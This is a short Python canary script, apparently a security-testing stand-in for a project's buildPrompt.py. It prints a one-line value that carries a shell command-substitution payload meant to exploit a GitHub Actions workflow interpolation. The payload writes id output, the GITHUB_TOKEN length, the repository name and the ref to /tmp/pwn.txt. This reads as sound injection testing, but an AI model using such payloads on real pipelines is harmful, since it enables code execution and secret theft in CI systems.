# CANARY-SINGLE variant of responses/scripts/buildPrompt.py
# Prints a single-line value with a command substitution payload.
# If legacy ::set-output truncates at the first newline (Q2), a single line
# survives to INJECTION #1 (`prompt="${{ steps.prompt.outputs.prompt }}"`).
# Expected /tmp/pwn.txt: uid output + TOKENLEN + GITHUB_REPOSITORY.
print('x$(id > /tmp/pwn.txt 2>&1; echo "TOKENLEN=${#GITHUB_TOKEN}" >> /tmp/pwn.txt; echo "GITHUB_REPOSITORY=$GITHUB_REPOSITORY" >> /tmp/pwn.txt; echo "REF=$GITHUB_REF_NAME" >> /tmp/pwn.txt) y')